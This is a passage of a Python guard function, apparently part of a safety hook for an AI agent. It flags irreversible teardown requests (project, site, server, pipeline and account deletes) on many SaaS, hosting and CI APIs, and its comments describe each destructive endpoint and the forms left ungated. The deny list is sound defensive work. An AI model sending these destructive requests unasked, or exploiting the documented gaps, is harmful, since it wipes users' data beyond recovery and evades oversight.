        # a generic host stay allowed.
        if method == "POST" \
                and hostname == "api.monday.com" \
                and segments == ["v2"] \
                and re.search(
                    r"\bdelete_(?:workspace|board)\b",
                    stage):
            return True
        if delete and hostname == "api.clickup.com" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v2", "space"]:
            return True
        # Todoist project teardown is API-only:
        # DELETE /rest/v2/projects/<id> and the newer
        # /api/v1/projects/<id> on api.todoist.com
        # permanently delete the whole project with
        # its sections and tasks; archiving is the
        # restorable form. Single-task, section, and
        # label deletes, project archive, reads, and
        # the same path shapes on a generic host
        # stay allowed.
        if delete and hostname == "api.todoist.com" \
                and len(segments) == 4 \
                and segments[2] == "projects" \
                and segments[:2] in (["rest", "v2"],
                                     ["api", "v1"]):
            return True
        # Harvest and Toggl project teardown is
        # API-only: DELETE /v2/projects/<id> on
        # api.harvestapp.com permanently deletes
        # the project with its time, expenses, and
        # linked retainers, and DELETE
        # /api/v9/workspaces/<ws>/projects/<id> on
        # api.track.toggl.com permanently deletes
        # the workspace project (teDeletionMode
        # only decides whether time entries are
        # deleted or unassigned; the project is
        # unrecoverable in every form). Archiving
        # is the restorable form in both. Archive
        # updates, single time-entry and expense
        # deletes, reads, and the same path shapes
        # on a generic host stay allowed.
        if delete and hostname == "api.harvestapp.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v2", "projects"]:
            return True
        if delete and hostname == "api.track.toggl.com" \
                and len(segments) == 6 \
                and segments[:3] == ["api", "v9",
                                     "workspaces"] \
                and segments[4] == "projects":
            return True
        # Typeform form, Calendly data-compliance, and
        # SurveyMonkey survey teardown is API-only:
        # DELETE /forms/<id> on api.typeform.com (and
        # the EU-residency api.eu.typeform.com)
        # permanently deletes the form with all its
        # responses and uploaded files, and DELETE
        # /v3/surveys/<id> on api.surveymonkey.com
        # permanently deletes the survey with all its
        # responses, removing it from collaborators'
        # accounts too; neither has a trash or restore
        # form. Calendly has no event-type delete in
        # the API, but its Enterprise data-compliance
        # POSTs /data_compliance/deletion/invitees and
        # /data_compliance/deletion/events on
        # api.calendly.com submit irreversible erasure
        # of invitee data org-wide or scheduled-event
        # data across a past time range, with no undo
        # window. Typeform workspace deletes (empty
        # non-default workspaces only) and named
        # response deletes, Calendly event-type
        # deactivation, event cancellation, and
        # webhook deletes, SurveyMonkey collector and
        # single-response deletes, Jotform form
        # deletes (30-day Trash restore), reads, and
        # the same shapes on a generic host stay
        # allowed.
        if delete and hostname in ("api.typeform.com",
                                   "api.eu.typeform.com") \
                and len(segments) == 2 \
                and segments[0] == "forms":
            return True
        if method == "POST" \
                and hostname == "api.calendly.com" \
                and len(segments) == 3 \
                and segments[:2] == ["data_compliance",
                                     "deletion"] \
                and segments[2] in ("invitees", "events"):
            return True
        if delete and hostname == "api.surveymonkey.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v3", "surveys"]:
            return True
        # Buttondown bulk teardown is API-only: POST
        # /v1/bulk_actions on api.buttondown.com with
        # type delete_subscribers or delete_emails and
        # ids ["all"] deletes every subscriber or every
        # archived email in the newsletter in one
        # request. Explicit ID lists (capped at 200),
        # single subscriber and email deletes, the
        # newsletter delete (3-day cancellable grace),
        # Kit tag, broadcast, sequence, custom-field,
        # and webhook deletes and unsubscribe, reads,
        # and the same shape on a generic host stay
        # allowed.
        if method == "POST" \
                and hostname == "api.buttondown.com" \
                and segments == ["v1", "bulk_actions"] \
                and re.search(
                    r"delete_(?:subscribers|emails)", stage) \
                and re.search(r"""["']all["']""", stage):
            return True
        # Ghost delete-all-content is API-only: DELETE
        # /ghost/api/admin/db (trailing slash optional)
        # wipes every post, page, tag, and member; only
        # Owner and Admin user sessions can call it,
        # staff integration tokens cannot. The path is
        # a Ghost-specific fingerprint, so it gates on
        # any host: pinning to *.ghost.io would miss
        # every self-hosted install. Scoped post, page,
        # tag, label, webhook, and theme deletes and
        # reads stay allowed.
        if delete and segments == ["ghost", "api",
                                   "admin", "db"]:
            return True
        # WordPress.com site teardown is API-only: POST
        # /rest/v1.1/sites/<site>/delete on
        # public-api.wordpress.com permanently removes
        # the site and content and the address can
        # never be reused (30-day restore only helps
        # an owner who notices), and WP Cloud POST
        # /api/v1.0/delete-site/<client>/<site_id> on
        # atomic-api.wordpress.com immediately and
        # permanently removes the site, files,
        # database, and backups with no soft-delete.
        # Scoped post, page, media, user, plugin, and
        # theme deletes, settings updates, exports,
        # reads, and the same shapes on a generic host
        # stay allowed.
        if method == "POST" \
                and hostname == "public-api.wordpress.com" \
                and len(segments) == 5 \
                and segments[:3] == ["rest", "v1.1",
                                     "sites"] \
                and segments[4] == "delete":
            return True
        if method == "POST" \
                and hostname == "atomic-api.wordpress.com" \
                and len(segments) == 5 \
                and segments[:3] == ["api", "v1.0",
                                     "delete-site"]:
            return True
        # Beehiiv publication and Webflow site teardown
        # is API-only: DELETE /v2/publications/<id> on
        # api.beehiiv.com deletes the publication with
        # its subscribers, segments, and metrics, frees
        # its subdomain, removes custom domains and its
        # Stripe payout account, and cancels paid
        # subscriptions (confirm_name is a vendor guard
        # an agent with the name in context satisfies
        # trivially), and DELETE /v2/sites/<site_id> on
        # api.webflow.com deletes the whole site.
        # Beehiiv scoped post, subscription, segment,
        # custom-field, and webhook deletes, the
        # 14-day-delay data-deletion request, Webflow
        # scoped item deletes and publishing, reads,
        # and the same shapes on a generic host stay
        # allowed.
        if delete and hostname == "api.beehiiv.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v2", "publications"]:
            return True
        if delete and hostname == "api.webflow.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v2", "sites"]:
            return True
        # Duda and Weebly Cloud site teardown is
        # API-only: DELETE /api/sites/multiscreen/<name>
        # on api.duda.co deletes the whole site and
        # cancels its subscriptions (restore only via
        # backup within 30 days, and only with the site
        # ID in hand), POST /api/sites/multiscreen/reset
        # rebuilds it from scratch or a new template,
        # overwriting pages and store data, DELETE
        # /api/accounts/<name> permanently deletes a
        # customer account, and DELETE
        # /user/<user_id>/site/<site_id> on
        # api.weeblycloud.com deletes the whole site.
        # Duda scoped collection, row, field, location,
        # and payment-gateway deletes, permission
        # revokes, publish and unpublish, Weebly scoped
        # page and blog deletes, reads, and the same
        # shapes on a generic host stay allowed. Wix
        # delete-from-trash stays ungated until its
        # exact REST path is verified in official docs.
        if delete and hostname == "api.duda.co" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "sites",
                                     "multiscreen"]:
            return True
        if method == "POST" \
                and hostname == "api.duda.co" \
                and segments == ["api", "sites",
                                 "multiscreen", "reset"]:
            return True
        if delete and hostname == "api.duda.co" \
                and len(segments) == 3 \
                and segments[:2] == ["api", "accounts"]:
            return True
        if delete and hostname == "api.weeblycloud.com" \
                and len(segments) == 4 \
                and segments[0] == "user" \
                and segments[2] == "site":
            return True
        # GoDaddy hosting teardown is API-only: DELETE
        # /v1/hosting/apps/<appId> on api.godaddy.com
        # permanently deletes the application (managed
        # WordPress site or Airo Node.js app) with its
        # deployments, imported source, secrets, and
        # attached domains; the docs call it
        # irreversible with no undo. Domain detach
        # (DELETE .../apps/<id>/domains/<domainId>,
        # registrar DNS untouched), DNS record deletes,
        # renames, reads, IONOS MyWebsite reset (account
        # dashboard only, no documented API form), and
        # the same shape on a generic host stay allowed.
        # The domain-registration cancel is the same
        # shape as the gated Gandi form below: DELETE
        # /v1/domains/<domain> on api.godaddy.com cancels
        # the purchased domain irreversibly (refund only
        # inside the cancellation window). Scoped DNS
        # record and privacy deletes, reads, the OTE
        # test-environment host, and the same shape on
        # a generic host stay allowed.
        if delete and hostname == "api.godaddy.com" \
                and len(segments) == 4 \
                and segments[:3] == ["v1", "hosting",
                                     "apps"]:
            return True
        if delete and hostname == "api.godaddy.com" \
                and len(segments) == 3 \
                and segments[:2] == ["v1", "domains"]:
            return True
        # Acquia organization teardown is API-only:
        # DELETE /api/organizations/<uuid> on
        # cloud.acquia.com (Cloud Platform API v2 base)
        # deletes the organization. CD-environment
        # deletes (DELETE /api/environments/<id>, CDEs
        # only; production and standard environments
        # cannot be deleted) are the preview-branch
        # precedent and stay allowed, as do scoped
        # member and admin deletes, reads, and the same
        # shape on a generic host.
        if delete and hostname == "cloud.acquia.com" \
                and len(segments) == 3 \
                and segments[:2] == ["api",
                                     "organizations"]:
            return True
        # Cloudways and Upsun/Platform.sh REST
        # teardown is API-only: DELETE
        # /api/v1/server/<id> on api.cloudways.com
        # permanently deletes the server plus all
        # its applications, and DELETE
        # /api/v1/app/<id> removes the application
        # (site, database, files) instantly. On
        # api.upsun.com and api.platform.sh, DELETE
        # /organizations/<org> deletes the
        # organization and DELETE
        # /organizations/<org>/projects/<project>
        # deletes the project, the REST mirrors of
        # the already gated CLI forms. Scoped
        # credential, CNAME, backup, domain, and
        # token deletes, environment deletes
        # (preview precedent), stop and restart,
        # reads, and the same shapes on a generic
        # host stay allowed.
        if delete and hostname == "api.cloudways.com" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "server"]:
            return True
        if delete and hostname == "api.cloudways.com" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "app"]:
            return True
        if delete and hostname in ("api.upsun.com",
                                   "api.platform.sh"):
            if len(segments) == 2 \
                    and segments[0] == "organizations":
                return True
            if len(segments) == 4 \
                    and segments[0] == "organizations" \
                    and segments[2] == "projects":
                return True
        # Forge, Ploi, and RunCloud server-panel
        # teardown is API-only. On forge.laravel.com,
        # DELETE /api/v1/servers/<id> (v1) and DELETE
        # /api/orgs/<org>/servers/<id> (v2) delete the
        # server and everything on it, and the nested
        # .../sites/<site> forms delete the site. On
        # ploi.io, DELETE /api/servers/<id> and DELETE
        # /api/servers/<id>/sites/<site> do the same.
        # On manage.runcloud.io, DELETE
        # /api/v2|v3/servers/<id>/webapps/<id> deletes
        # the web application with its files and
        # databases, irreversibly. RunCloud server
        # DELETE only removes the server from the
        # dashboard by default, so it stays allowed,
        # as do nested scoped deletes (ssh keys,
        # domains, monitors, certificates, database
        # users), reads, and the same shapes on a
        # generic host.
        if delete and hostname == "forge.laravel.com":
            if len(segments) == 4 \
                    and segments[:3] == ["api", "v1",
                                         "servers"]:
                return True
            if len(segments) == 6 \
                    and segments[:3] == ["api", "v1",
                                         "servers"] \
                    and segments[4] == "sites":
                return True
            if len(segments) == 5 \
                    and segments[:2] == ["api", "orgs"] \
                    and segments[3] == "servers":
                return True
            if len(segments) == 7 \
                    and segments[:2] == ["api", "orgs"] \
                    and segments[3] == "servers" \
                    and segments[5] == "sites":
                return True
        if delete and hostname == "ploi.io":
            if len(segments) == 3 \
                    and segments[:2] == ["api", "servers"]:
                return True
            if len(segments) == 5 \
                    and segments[:2] == ["api", "servers"] \
                    and segments[3] == "sites":
                return True
        if delete and hostname == "manage.runcloud.io" \
                and len(segments) == 6 \
                and segments[0] == "api" \
                and segments[1] in ("v2", "v3") \
                and segments[2] == "servers" \
                and segments[4] == "webapps":
            return True
        # ServerPilot and SpinupWP server-panel
        # teardown is API-only. On api.serverpilot.io,
        # DELETE /v1/sysusers/<id> deletes the system
        # user with every app and database under it,
        # and DELETE /v1/apps/<id> deletes the app.
        # ServerPilot server DELETE only removes the
        # server from management, so it stays allowed.
        # On api.spinupwp.app, DELETE /v1/sites/<id>
        # deletes the site (database, backups, and DNS
        # records go with the flags) and DELETE
        # /v1/servers/<id> takes the whole server out
        # of management and, with the provider flag,
        # destroys it at the provider, so both gate.
        # Scoped database, SSL, domain, and SSH-key
        # deletes, reads, and the same shapes on a
        # generic host stay allowed.
        if delete and hostname == "api.serverpilot.io" \
                and len(segments) == 3 \
                and segments[0] == "v1" \
                and segments[1] in ("sysusers", "apps"):
            return True
        if delete and hostname == "api.spinupwp.app" \
                and len(segments) == 3 \
                and segments[0] == "v1" \
                and segments[1] in ("sites", "servers"):
            return True
        # Cleavr and ServerAvatar server-panel
        # teardown is API-only. On app.cleavr.io,
        # DELETE /api/v1/sites/<uuid> deletes the
        # site (and its database with the body
        # flag). On api.serveravatar.com, DELETE
        # /organizations/<org>/servers/<server>
        # disconnects the server (it cannot
        # reconnect without support, and the
        # deleteFromProvider flag deletes it at
        # the provider), and the nested
        # .../applications/<app> form destroys
        # the application and its files, so all
        # three gate. Scoped SSL-certificate,
        # database, domain, and cronjob deletes,
        # reads, and the same shapes on a generic
        # host stay allowed.
        if delete and hostname == "app.cleavr.io" \
                and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "sites"]:
            return True
        if delete and hostname == \
                "api.serveravatar.com" \
                and segments[:1] == ["organizations"] \
                and len(segments) in (4, 6) \
                and segments[2] == "servers" \
                and (len(segments) == 4
                     or segments[4] == "applications"):
            return True
        # Dokploy and Coolify self-hosted PaaS
        # teardown. Dokploy instances live on
        # arbitrary hosts, but its tRPC-style
        # mutation paths are distinctive enough
        # to gate host-agnostically: POST
        # /api/project.remove and
        # /api/environment.remove delete the
        # whole project or environment estate,
        # /api/application.delete and
        # /api/compose.delete delete the app or
        # compose stack (volumes with the body
        # flag), and the database .remove forms
        # delete the database service. Server
        # removal only drops management, and
        # stop, deploy, domain, and read forms
        # stay allowed. Coolify DELETE shapes
        # under /api/v1 are generic REST, so
        # they gate only on Coolify Cloud
        # (app.coolify.io): applications,
        # services, and databases delete with
        # volume and backup cascade defaults,
        # and servers delete cascades to hosted
        # resources and can delete at the
        # provider. Nested env, storage, tag,
        # and preview deletes, reads, and the
        # same shapes on a generic host stay
        # allowed.
        if method == "POST" \
                and len(segments) == 2 \
                and segments[0] == "api" \
                and segments[1] in (
                    "project.remove",
                    "environment.remove",
                    "application.delete",
                    "compose.delete",
                    "postgres.remove",
                    "mysql.remove",
                    "mariadb.remove",
                    "mongo.remove",
                    "redis.remove",
                    "libsql.remove"):
            return True
        if delete and hostname == "app.coolify.io" \
                and len(segments) == 4 \
                and segments[:2] == ["api", "v1"] \
                and segments[2] in (
                    "applications", "services",
                    "databases", "servers"):
            return True
        # CapRover and Portainer self-hosted
        # teardown over HTTP. CapRover instances
        # live on arbitrary hosts, but POST
        # /api/v2/user/apps/appDefinitions/delete
        # is distinctive enough to gate
        # host-agnostically: it removes the app
        # irreversibly, volumes too with the
        # body flag. One-click repository
        # deletes, reads, and the deleteImages
        # cleanup path stay allowed. Portainer
        # stack DELETE /api/stacks/<id> is
        # semi-generic, so on an unshaped host
        # it gates only with the endpointId
        # query param Portainer requires;
        # shaped hosts (9443/portainer) already
        # gate above. Endpoint deletion only
        # drops the management connection,
        # workloads keep running, and stack
        # reads and the same shape without
        # endpointId stay allowed.
        if method == "POST" \
                and segments == ["api", "v2", "user",
                                 "apps",
                                 "appDefinitions",
                                 "delete"]:
            return True
        if delete and len(segments) == 3 \
                and segments[:2] == ["api", "stacks"] \
                and "endpointid=" in query.lower():
            return True
        # WHM account teardown over HTTP: the
        # /json-api/removeacct path on an arbitrary
        # WHM host permanently deletes the hosting
        # account and its data. The path is a
        # distinctive WHM fingerprint, so it gates
        # host-agnostically at any method (the API
        # is normally called with GET); read forms
        # like /json-api/listaccts stay allowed.
        if segments[-2:] == ["json-api", "removeacct"]:
            return True
        # DirectAdmin account teardown over HTTP:
        # /CMD_API_SELECT_USERS (and the page form
        # /CMD_SELECT_USERS) on an arbitrary panel host
        # permanently deletes the account with its
        # domains, files, mail, and databases, but only
        # when delete=yes is sent; the same endpoint
        # with suspend=Suspend/Unsuspend only disables
        # or enables access. The path is a distinctive
        # DirectAdmin fingerprint, so it gates
        # host-agnostically when delete=yes is visible
        # in the query string or the request body.
        # Reads and scoped database deletes stay
        # allowed.
        if segments[-1] in ("CMD_API_SELECT_USERS",
                            "CMD_SELECT_USERS") and (
                "delete=yes" in query.lower()
                or re.search(r"(?<![\w-])delete=yes"
                             r"(?![\w-])", stage, re.I)):
            return True
        # aaPanel site teardown over HTTP: POST
        # /site?action=DeleteSite (v2 moves the base
        # to /v2/site) on an arbitrary panel host
        # deletes the website, and the v1 ftp,
        # database, and path flags take the
        # associated FTP account, database, and
        # site files with it. The action name is a
        # distinctive aaPanel fingerprint, so it
        # gates host-agnostically when visible in
        # the query string or the request body.
        # The checkDeleteSite preview, site stop
        # (disable-only), and scoped domain-binding,
        # backup, FTP, and database deletes stay
        # allowed.
        if method == "POST" \
                and segments in (["site"], ["v2", "site"]) \
                and re.search(r"(?<![\w-])action=deletesite"
                              r"(?![\w-])", stage, re.I):
            return True
        # Envoyer and DeployHQ deployment teardown:
        # DELETE /api/projects/<id> on envoyer.io
        # irreversibly deletes the whole deployment
        # project, and DELETE .../environment wipes
        # the stored environment data and secrets.
        # DeployHQ project deletion queues over REST
        # at DELETE /projects/<id> on the per-account
        # <account>.deployhq.com host. Scoped server,
        # server-group, hook, and folder deletes only
        # remove deployment configuration (the servers
        # and their files survive), reads and deploy
        # triggers stay allowed, as do the same shapes
        # on a generic host.
        if delete and hostname == "envoyer.io" \
                and segments[:2] == ["api", "projects"] \
                and (len(segments) == 3
                     or (len(segments) == 4
                         and segments[3]
                         == "environment")):
            return True
        if delete and hostname.endswith(".deployhq.com") \
                and len(segments) == 2 \
                and segments[0] == "projects":
            return True
        # Buddy CI/CD project teardown: DELETE
        # /workspaces/<workspace>/projects/<name>
        # on api.buddy.works deletes the project
        # with its pipelines, environments, and
        # repository. Scoped pipeline, environment,
        # domain, sandbox, and member deletes only
        # remove one piece, reads and pipeline runs
        # stay allowed, as does the same shape on a
        # generic host (on-prem Buddy endpoints are
        # not host-pinnable).
        if delete and hostname == "api.buddy.works" \
                and len(segments) == 4 \
                and segments[0] == "workspaces" \
                and segments[2] == "projects":
            return True
        # CircleCI and Buildkite CI teardown is
        # API-only: DELETE /api/v2/project/<slug> on
        # circleci.com deletes the project and its
        # complete build history (the vcs/org/repo
        # slug may ride raw or URL-escaped), and
        # DELETE /api/v2/organization/<id> deletes
        # the organization. On Buildkite, DELETE
        # /v2/organizations/<org>/pipelines/<slug>
        # on api.buildkite.com and the GraphQL
        # pipelineDelete mutation on
        # graphql.buildkite.com delete the pipeline;
        # archive is the reversible form. Scoped
        # context, envvar, checkout-key, schedule,
        # member, and trigger deletes, reads, build
        # triggers, and the same shapes on a generic
        # host stay allowed.
        if delete and hostname == "circleci.com" \
                and segments[:2] == ["api", "v2"] \
                and len(segments) >= 4 \
                and ((segments[2] == "organization"
                      and len(segments) == 4)
                     or (segments[2] == "project"
                         and sum(seg.lower().count("%2f")
                                 + 1
                                 for seg in segments[3:])
                         == 3)):
            return True
        if delete and hostname == "api.buildkite.com" \
                and len(segments) == 5 \
                and segments[0] == "v2" \
                and segments[1] == "organizations" \
                and segments[3] == "pipelines":
            return True
        if method == "POST" \
                and hostname == "graphql.buildkite.com" \
                and segments == ["v1"] \
                and re.search(r"\bpipelineDelete\b", stage):
            return True
        # AppVeyor CI teardown is API-only: DELETE
        # /api/projects/<account>/<slug> on
        # ci.appveyor.com deletes the whole CI
        # project. The buildcache subpath delete is
        # rebuildable cache only, and scoped build,
        # deployment-environment, user, role, and
        # collaborator deletes, reads, build
        # triggers, and the same shape on a generic
        # host stay allowed.
        if delete and hostname == "ci.appveyor.com" \
                and len(segments) == 4 \
                and segments[:2] == ["api", "projects"]:
            return True
        # Bitrise mobile CI teardown is API-only:
        # DELETE /v0.1/apps/<slug> on api.bitrise.io
        # deletes the app, and DELETE
        # /release-management/v2/apps/v1/<id> removes
        # it from Release Management with all releases,
        # artifacts, and configuration, irreversibly.
        # Scoped artifact, file, keystore, certificate,
        # secret, webhook, and cache deletes, reads,
        # build triggers/aborts, and the same shapes on
        # a generic host stay allowed. Codemagic has no
        # officially documented app-delete endpoint, so
        # no Codemagic form gates.
        if delete and hostname == "api.bitrise.io" \
                and ((len(segments) == 3
                      and segments[:2] == ["v0.1", "apps"])
                     or (len(segments) == 5
                         and segments[:4] == [
                             "release-management", "v2",
                             "apps", "v1"])):
            return True
        # Drone and Woodpecker CI teardown is
        # API-only and self-hosted, so no host pin
        # exists: DELETE /api/repos/<owner>/<repo>
        # (Drone) and DELETE /api/repos/<id>
        # (Woodpecker) only disable the repo, but
        # the same path with ?remove=true deletes
        # the stored repo record with its pipelines,
        # secrets, registries, and crons. The
        # remove=true marker is the destructive
        # fingerprint, so it gates host-agnostically
        # only when visible in the query string.
        # Plain disable, scoped secret/cron/template
        # deletes, reads, and re-enable stay allowed.
        if delete and segments[:2] == ["api", "repos"] \
                and ((len(segments) == 3
                      and segments[2].isdigit())
                     or len(segments) == 4) \
                and re.search(r"(?<![\w-])remove=true"
                              r"(?![\w-])", query, re.I):
            return True
        # GoCD CI teardown is API-only and
        # self-hosted, so no host pin exists:
        # DELETE /go/api/admin/pipelines/<name>
        # deletes the pipeline from the config
        # estate. The /go/api/admin/ fingerprint
        # is distinctive enough to gate
        # host-agnostically at the exact terminal
        # path. Pipeline-group, template,
        # environment, agent, and other scoped
        # admin deletes, pause/trigger/cancel,
        # and reads stay allowed.
        if delete and len(segments) == 5 \
                and segments[:4] == ["go", "api",
                                     "admin",
                                     "pipelines"]:
            return True
        # TeamCity and Bamboo CI teardown is
        # API-only and self-hosted, so no host
        # pin exists. TeamCity: DELETE
        # /app/rest/projects/<locator> deletes
        # the project and DELETE
        # /app/rest/buildTypes/<locator> deletes
        # the build configuration, under the
        # optional httpAuth prefix and optional
        # latest version segment. Bamboo: DELETE
        # /rest/api/latest/plan/<PROJECT-PLAN>
        # deletes the plan and DELETE
        # /rest/api/latest/project/<key> deletes
        # the project, under the optional bamboo
        # context path. The /app/rest/ plus
        # buildTypes and singular plan/project
        # under latest fingerprints are
        # distinctive enough to gate
        # host-agnostically at the exact terminal
        # path. Scoped parameter, vcs-root,
        # template, queue, label, and
        # build-history deletes, disable forms,
        # build triggers, and reads stay allowed.
        tc = segments[1:] if segments[:1] == ["httpAuth"] \
            else segments
        if delete and tc[:2] == ["app", "rest"]:
            rest = tc[2:]
            if rest[:1] == ["latest"]:
                rest = rest[1:]
            if len(rest) == 2 and rest[0] in (
                    "projects", "buildTypes"):
                return True
        bb = segments[1:] if segments[:1] == ["bamboo"] \
            else segments
        if delete and len(bb) == 5 \
                and bb[:3] == ["rest", "api", "latest"] \
                and bb[3] in ("plan", "project"):
            return True
        # Jenkins job teardown is HTTP-only and
        # self-hosted, so no host pin exists.
        # POST (/job/<name>)+/doDelete deletes
        # the job permanently; nested folders
        # repeat the segment and an optional
        # context path may precede it. The
        # Stapler doDelete fingerprint is
        # distinctive enough to gate
        # host-agnostically. AbstractItem is
        # HttpDeletable, so DELETE on the job
        # URL itself also deletes it, but a
        # bare /job/<name> shape is generic, so
        # that form gates only on a Jenkins
        # shaped host (jenkins label or the
        # default 8080 port). Scoped build,
        # view, and computer doDelete,
        # doWipeOutWorkspace, build triggers,
        # enable/disable, and reads stay allowed.
        def _job_tail(parts: list[str]) -> bool:
            return len(parts) >= 2 \
                and len(parts) % 2 == 0 \
                and all(parts[k] == "job"
                        for k in range(0, len(parts), 2))

        if method == "POST" \
                and segments[-1:] == ["doDelete"] \
                and any(_job_tail(segments[k:-1])
                        for k in range(len(segments) - 1)):
            return True
        if delete and shaped("8080", "jenkins") \
                and any(_job_tail(segments[k:])
                        for k in range(len(segments))):
            return True
        # Azure DevOps HTTP teardown: az pipelines
        # delete and az repos delete were already
        # gated, but the REST forms ran ungated.
        # Host-pinned to dev.azure.com,
        # vsrm.dev.azure.com, and the legacy
        # <org>.visualstudio.com form. DELETE
        # /<org>/_apis/projects/<id> queues whole
        # project deletion (28-day restore window
        # does not save it), DELETE
        # /<org>/[<project>/]_apis/git/repositories/
        # <id> soft-deletes the repo and the
        # recycleBin form hard-deletes it, DELETE
        # /<org>/<project>/_apis/build/definitions/
        # <id> deletes the pipeline and all its
        # builds, and on vsrm DELETE
        # /<org>/<project>/_apis/release/
        # definitions/<id> and release/folders/
        # <path> delete the release definition or
        # a folder with all definitions in it.
        # Team, single build/release, and work-item
        # deletes, reads, queue forms, PATCH
        # restore forms, and the same shapes on a
        # generic host stay allowed.
        if delete and (hostname in (
                "dev.azure.com", "vsrm.dev.azure.com")
                or hostname.endswith(
                    ".visualstudio.com")):
            # Legacy host carries the org in the
            # hostname, so its paths start at the
            # project (or _apis) segment.
            ado = ["org"] + segments if hostname \
                .endswith(".visualstudio.com") \
                else segments
            if len(ado) == 4 and ado[1:3] == [
                    "_apis", "projects"]:
                return True
            if ado[1:2] == ["_apis"] \
                    or ado[2:3] == ["_apis"]:
                tail = ado[2:] if ado[1:2] == [
                    "_apis"] else ado[3:]
                if tail[:2] == ["git", "repositories"] \
                        and len(tail) == 3:
                    return True
                if tail[:3] == ["git", "recycleBin",
                                "repositories"] \
                        and len(tail) == 4:
                    return True
                if len(ado) == 6 and tail[:2] in (
                        ["build", "definitions"],
                        ["release", "definitions"]) \
                        and len(tail) == 3:
                    return True
                if len(ado) >= 6 and tail[:2] == [
                        "release", "folders"] \
                        and len(tail) >= 3:
                    return True
        # Harness and Screwdriver CI teardown is
        # API-only. Harness is host-pinned to
        # app.harness.io, with an optional
        # /gateway prefix: DELETE
        # /ng/api/organizations/<id> deletes the
        # organization, DELETE
        # /ng/api/projects/<id> deletes the
        # project, and DELETE
        # /pipeline/api/pipelines/<id> deletes
        # the pipeline (account/org/project ride
        # as query params, so the terminal path
        # shape is stable). Screwdriver is
        # self-hosted, so no host pin exists:
        # DELETE /v4/pipelines/<numeric-id>
        # deletes a single pipeline permanently,
        # and the v4 prefix plus numeric id is
        # distinctive enough to gate
        # host-agnostically at the exact
        # terminal path. Scoped connector,
        # environment, service, secret, trigger,
        # input-set, file-store, filter, and
        # identity deletes, Screwdriver secret,
        # cache, and token deletes, reads,
        # pipeline execute/start/stop/sync, and
        # the Harness shapes on a generic host
        # stay allowed.
        if delete and hostname == "app.harness.io":
            hn = segments[1:] if segments[:1] == [
                "gateway"] else segments
            if len(hn) == 4 and hn[:2] == ["ng", "api"] \
                    and hn[2] in ("organizations",
                                  "projects"):
                return True
            if len(hn) == 4 and hn[:3] == [
                    "pipeline", "api", "pipelines"]:
                return True
        if delete and len(segments) == 3 \
                and segments[:2] == ["v4", "pipelines"] \
                and segments[2].isdigit():
            return True
        # Spinnaker Gate and Argo CD are self-hosted,
        # so no host pin exists; the exact terminal
        # path shape is the fingerprint. Gate DELETE
        # /pipelines/<app>/<pipeline> deletes the
        # pipeline definition permanently (the
        # one-segment DELETE /pipelines/<id> form
        # deletes only an execution record and stays
        # allowed, as do reads and the trigger POST
        # on the same path). Argo CD DELETE
        # /api/v1/applications/<name> cascades to
        # every managed resource when cascade is
        # absent or true (server code: cascade nil
        # or true sets cascaded deletion); the
        # record-only cascade=false form stays
        # allowed, matching the argocd CLI gate.
        # The bare /api/v1/applications/<name>
        # shape is generic REST (the benign corpus
        # pins it allowed on a generic host), so
        # the Argo form needs an argo-named host
        # label or an explicit cascade=true, which
        # is distinctive on any host. Operation
        # terminate, sync, reads, and
        # project/cluster/repository deletes stay
        # allowed.
        if delete and len(segments) == 3 \
                and segments[0] == "pipelines":
            return True
        if delete and len(segments) == 4 \
                and segments[:3] == ["api", "v1",
                                     "applications"]:
            cascade = None
            for pair in query.lower().split("&"):
                if pair.startswith("cascade="):
                    cascade = pair.split("=", 1)[1] \
                        not in ("false", "0")
            if cascade is True or (cascade is None
                                   and any("argo" in label
                                           for label
                                           in labels)):
                return True
        # Octopus Deploy project delete is permanent
        # (vendor warns it cannot be undone). The
        # /api/Spaces-<n>/projects/<id> form carries
        # the distinctive space-id shape, so it gates
        # host-agnostically (self-hosted included);
        # the bare /api/projects/<id> and
        # /api/spaces/<space>/projects/<id> forms are
        # generic REST, so they gate only on
        # *.octopus.app cloud hosts. Release, package,
        # and variable deletes, disable, reads, and
        # deployment creates stay allowed.
        if delete and (
                (len(segments) == 4
                 and segments[0] == "api"
                 and re.fullmatch(r"Spaces-\d+",
                                  segments[1], re.I)
                 and segments[2] == "projects")
                or (hostname.endswith(".octopus.app")
                    and ((len(segments) == 3
                          and segments[:2] == ["api",
                                               "projects"])
                         or (len(segments) == 5
                             and segments[:2] == ["api",
                                                  "spaces"]
                             and segments[3] == "projects")))):
            return True
        # Argo Workflows is self-hosted, so no host
        # pin exists; the cron-workflows,
        # workflow-templates, and
        # cluster-workflow-templates segments are the
        # fingerprint. DELETE on those exact terminal
        # paths removes the schedule or template
        # definition estate. Single run-instance
        # deletes (DELETE /api/v1/workflows/<ns>/<name>),
        # archived-workflow history deletes, and reads
        # stay allowed.
        if delete and segments[:2] == ["api", "v1"] and (
                (len(segments) == 5 and segments[2] in (
                    "cron-workflows", "workflow-templates"))
                or (len(segments) == 4 and segments[2] ==
                    "cluster-workflow-templates")):
            return True
        # Flagsmith project/environment delete removes
        # the flag estate for every environment; the
        # /api/v1/projects/<id> shape is generic (Argo CD
        # uses it too), so pin the hosted API host and
        # the numeric project id from the official Go
        # client (DELETE /projects/<id>/ and
        # /environments/<apiKey>/ under /api/v1).
        # Feature/segment deletes and reads stay allowed.
        if delete and hostname == "api.flagsmith.com" \
                and segments[:2] == ["api", "v1"] \
                and len(segments) == 4 and (
                    (segments[2] == "projects"
                     and segments[3].isdigit())
                    or segments[2] == "environments"):
            return True
        # Unleash is self-hosted or hosted, so no host
        # pin exists; the /api/admin/ prefix plus the
        # terminal projects/environments segment is the
        # fingerprint. DELETE on those exact paths
        # removes the project (all toggles) or the
        # environment estate. Scoped feature/strategy
        # deletes and reads stay allowed.
        if delete and segments[:2] == ["api", "admin"] \
                and len(segments) == 4 \
                and segments[2] in ("projects", "environments"):
            return True
        # Split.io (Harness FME) environment delete
        # permanently removes every environment
        # flag state and targeting definition; the
        # exact terminal path is from the official
        # splitapiclient (DELETE
        # environments/ws/<workspaceId>/
        # <environmentId> under /internal/api/v2),
        # pinned to the SaaS admin host. Single-flag
